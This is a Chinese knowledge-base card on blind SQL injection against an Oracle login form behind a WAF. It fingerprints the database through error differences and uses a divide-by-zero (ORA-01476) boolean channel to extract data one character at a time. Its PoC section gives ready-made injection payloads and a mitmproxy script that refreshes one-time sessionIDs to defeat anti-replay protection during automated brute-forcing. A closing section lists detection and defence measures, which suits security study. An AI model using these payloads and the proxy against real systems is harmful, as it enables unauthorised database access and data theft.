---
id: web-generic-sqli-oracle-login-error-diff-divzero-ascii-blind
title: Oracle 登录框 WAF 受限手注：报错差分排除 DBMS + ascii 与 1/(ascii(x)-guess) 除零报错盲注（mitmproxy 刷新一次性 sessionID）
type: scenario
domain: web
path: web/generic/sqli
technique: oracle-login-error-differential-fingerprint-divzero-ascii-blind
tags:
- sqli
- oracle
- waf-bypass
- error-based
- boolean-blind
- divide-by-zero
- fingerprint
- ascii
- mitmproxy
- anti-replay-token
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1021
  verified_at: '2026-12-10T02:42:59+08:00'
  notes: '已对照原文并补读关键图 10/21：02 为 查询数据库失败 报错框；03 为 POST /login 请求含一次性 sessionID 与 authData、正常响应 69 字节与 不正确的用户名或密码 文案；06 为 1=1 # 报错、08 为 1=1 --+ 正常；11/12 为 like 不报错、ilike 报错排除 PostgreSQL；14/16 为 ORA-01476 除零（SELECT 1/0 与 1=(1/(ASCII(a)-97))）；18 为 -98 like 1 正常失败；21 为 Yakit 爆破响应大小 69 与命中 100 时 57 字节并回显查询数据库失败。卡片的报错差分指纹、ascii 可用性、除零布尔信道、sessionID mitmproxy 刷新、57/69 字节与 100 均与原文一致。修正一处：变体段落原写 CASE/AND/等号不可用，但原文校准阶段实际用 =1 触发过除零且未测 CASE/AND，已改为常规 payload 失效时采用 like 1 的 inline 形式；cards.json 的 dedup_review 同样有此措辞但不影响独立成卡结论（与 CASE WHEN+sqlmap 卡 PoC 与场景不同，非同链）。原文无受影响版本声明，已 set-versions --clear。其余 11 张为登录页/sqlmap/报错面板截图，正文与已读图已覆盖，策略性未读。'
url: /docs/web/generic/sqli/web-generic-sqli-oracle-login-error-diff-divzero-ascii-blind/
draft: false
kb_aliases:
- Oracle 登录框报错差分指纹
- 1/(ascii(x)-n) 除零盲注
- 除零报错布尔信道
- ascii 函数可用性 fuzz
- 一次性 sessionID mitmproxy 替换
- 查询数据库失败 差分
---

## 一句话结论

当 WAF 让 sqlmap 与 union/常规 payload 全部失效、只剩「业务失败」和「数据库报错」两种响应可区分时，可在 Oracle 登录框注入点用注释符/运算符/LIKE 的**报错差分**排除 DBMS，再用 `1/(ascii(expr)-猜测值) like 1` 把「猜测命中」映射为除零报错（ORA-01476）、未命中映射为正常失败，逐字符爆破数据；若请求带一次性短时效 sessionID，则用 mitmproxy 在每次请求前重新获取并替换，才能支撑 Intruder 级自动化爆破。

## 原理

- **两态响应就是最小 oracle**：目标正常失败返回 `{"success":false,"message":"不正确的用户名或密码！"}`，SQL 执行异常返回 `{"success":false,"message":"查询数据库失败"}`。任何「语法被接受/不被接受」的差分都能编码成布尔值，因此即使不看报错内容、不回显数据，也能做指纹与盲注。
- **数据库排除法（基于语法接受与否，而非回显）**：
  - `#` 是 MySQL 独有注释：`admin'or 1=1 #` 报错 → `#` 不是注释 → 不是 MySQL；
  - `^` 在 MySQL 是位异或运算符：`'a'^'a'=1` 报错 → 不支持该运算符 → 再排 MySQL；
  - `LIKE` 各主流库都支持，`ILIKE` 只有 PostgreSQL 有：`'a'like'a'` 正常而 `'a'ilike'a'` 报错 → 排除 PostgreSQL；JSP 站点先排除 MSSQL 后即锁定 Oracle。
- **Oracle 除零特性**：`1/0` 抛 `ORA-01476: divisor is equal to zero`，整个语句失败并进入应用的数据库错误分支（MySQL 的 `1/0` 返回 NULL 不报错，这是 Oracle 特有原语）。把条件做成除数：`1/(ascii(expr)-guess)`，当 `ascii(expr)` 恰等于 guess 时除数为 0 → 报错；不相等时得到非零数值，外层 `like 1` 对非 1 数值为假 → 走正常失败。于是「数据库报错/正常失败」直接编码了「命中/未命中」。
- **为什么用 ascii 单字符**：`ascii(expr)` 取首字符编码，如 `ASCII(USER)=100` 说明当前 schema 名首字符为 `d`；配合 `substr(expr,n,1)` 可逐位提取任意字符串。
- **验证除零信道**：先在本地/测试实例上验证 `1/(ASCII('a')-97)` 报 ORA-01476、`-100` 返回 no data found，再在目标上校准，避免把语法错当成命中。
- **一次性 sessionID**：每次请求必须携带服务器新签发且有效期极短的 sessionID，无法预取批量使用；mitmproxy 的 request hook 先 POST 认证接口取新 sessionID，再把请求体中的占位符替换掉，使任意 HTTP 工具（sqlmap/Yakit/Intruder）的每次请求都合法。这也是 sqlmap 直接跑不动（提示参数不可注入）的原因之一。
- **万能密码不成立也不矛盾**：`admin' or 1=1 --+` 闭合成功但未登录成功，说明登录还依赖其他字段（如客户端提交的 authData 等）校验；注入点仍可作为数据提取通道，只是不能一步登录绕过。

## 触发条件

- 登录框等参数被拼接进 Oracle SQL 且单引号可闭合，应用存在「正常业务失败」与「数据库报错」两类可区分响应（文案/状态码/响应长度不同）。
- WAF 放行 `ascii`、`like`、除号 `/`、`--+` 注释等基本元素；原文环境如此，被拦时见变体替换思路。
- 站点的 DBMS 指纹未通过更直接的回显暴露（无 UNION/无报错内容），只能靠语法差分排除。
- 如需自动化爆破：请求带一次性/短时效 token，需能访问签发接口并具备中间层替换能力。

## 利用步骤

1. 单引号探测：`username=admin'` → 报错「查询数据库失败」→ 确认错误可观察且与业务失败可区分。
2. 闭合与结构确认：`admin' or 1=1 --+` → 无语法错误（登录不一定成功，但代码已闭合）。
3. DBMS 差分指纹（按是否报错判真假）：
   - `admin'or 1=1 #` → 报错 → `#` 非注释 → 非 MySQL；
   - `admin'OR'a'^'a'=1--+` → 报错 → 不支持 `^` → 再排 MySQL；
   - `admin'OR'a'like'a'--+` → 正常失败，`admin'OR'a'ilike'a'--+` → 报错 → 排除 PostgreSQL → 判为 Oracle。
4. 函数可用性 fuzz：`admin'or ascii('a')=1--+` 无语法错误 → ascii 可用。盲区下每个报错都要区分「语法错 / 函数不可用 / WAF 拦截」，逐个函数试探。
5. 校准除零信道：`'or+(1/(ascii('a')-97))like 1--+` 报错（97=ascii('a')，除数为 0），换成 `-98` 则正常失败 → 信道成立。
6. 逐字符提取：`'or+(1/(ascii(user)-{猜测}))like 1--+`，用 Yakit/Burp Intruder 对猜测值 90–110 爆破，以响应长度/文案为 oracle：报错响应 57 字节的猜测即命中，其余 69 字节。原文据此得到 `ascii(user)=100`（当前 schema 名首字符 `d`）。
7. 多字符数据用 `ascii(substr(expr,N,1))` 推进 N 重复爆破（原文未展开）。
8. 自动化请求前搭 token 刷新代理：请求体 sessionID 填占位符，mitmproxy 每次转发前重新取 sessionID 并替换；工具流量指向该代理即可。

## PoC

```text
# 单引号触发报错
username=admin'

# 数据库排除：# / ^ / ilike 报错，like 不报错 → Oracle
username=admin'or 1=1 #
username=admin'OR'a'^'a'=1--+
username=admin'OR'a'like'a'--+
username=admin'OR'a'ilike'a'--+

# ascii 可用性
username=admin'or ascii('a')=1--+

# 除零布尔信道校准：-97 报错（除数为 0），-98 正常失败
username='or+(1/(ascii('a')-97))like 1--+
username='or+(1/(ascii('a')-98))like 1--+

# 提取当前 schema 首字符：爆破 90-110，命中值 100 时除零报错，响应 57 字节（其余 69 字节）
username='or+(1/(ascii(user)-{int(90-110)}))like 1--+
```

一次性 token 的 mitmproxy 刷新（要点，占位符方案）：

```python
import requests

AUTH_URL = "http://target/"
TARGET_VALUE = "__daisukidayo__"

def fetch_sid():
    r = requests.post(AUTH_URL, data={"authType": "md5"},
                      headers={"Content-Type": "application/x-www-form-urlencoded"})
    return r.json().get("sessionID", "default_sid")

def request(flow):
    if flow.request.method == "POST" and \
            "application/x-www-form-urlencoded" in flow.request.headers.get("Content-Type", ""):
        flow.request.text = flow.request.text.replace(TARGET_VALUE, fetch_sid())
```

启动 `mitmdump -s proxy.py --listen-host 127.0.0.1 --listen-port 18080`，被测工具流量走该代理，参数里 sessionID 填占位符。

## 变体与关联

- 与 [[web-generic-sqli-oracle-case-divzero-error-boolean-oracle]]：相同点是都用 Oracle 除零报错作布尔信道；差异是该卡以 `CASE WHEN cond THEN 1 ELSE 1/0 END` + sqlmap boolean_blind 定制为主线，本卡是被 WAF 限制、sqlmap/常规 payload 失效时改用 `1/(expr) like 1` 的 inline 形式（原文校准阶段也实测过 `1/(ascii('a')-97)=1` 除零，`like 1` 是随后爆破采用的变体），并附登录框报错差分指纹、函数 fuzz 与一次性 token 刷新流程。
- 除零构造变体：`1/(case when 条件 then 0 else 1 end)`；全角/外层比较也可换 `=1`、`>=0` 等，取决于 WAF 放行情况。
- 其他库的同族 oracle：MySQL `exp(710)` 溢出报错、达梦除零/exp 溢出；思路一致——找「条件命中 → 稳定报错」的表达式。
- 指纹替代：`from dual` 必需性、`nvl2`、`sys.user_tables` 等系统对象存在性探测，见 [[web-generic-sqli-db-fingerprint-oracle-mysql-mssql]]。
- 一次性 token 的刷新还可前置到字段枚举、口令爆破等任何防重放场景（签发接口可匿名 POST 即可）。
- 边界：报错页与正常页一致时除零信道不成立；签发接口失效流控/需登录时代理方案失效；原文站点慢且封 IP，仅提取到 `ascii(user)`，未 dump 业务表。

## 检测与防御

- 检测：登录参数中出现 `ascii(`、`ilike`、`1/(`、`like 1`、`--+` 等组合；同一字段短时间内重复请求且猜测值递增；响应在「查询数据库失败」与「用户名或密码错误」间高频交替；同一客户端先 POST 签发接口取 sessionID 再立即用于业务请求的自动化节奏。
- 防御：参数化查询/预编译；登录查询参数白名单与长度限制；数据库异常与业务失败统一返回同一文案与状态码、关闭错误详情，破坏两态 oracle；sessionID 绑定客户端指纹并限制签发频率；WAF 补充除号+函数+注释组合检测，同时注意注释/编码变形绕过。
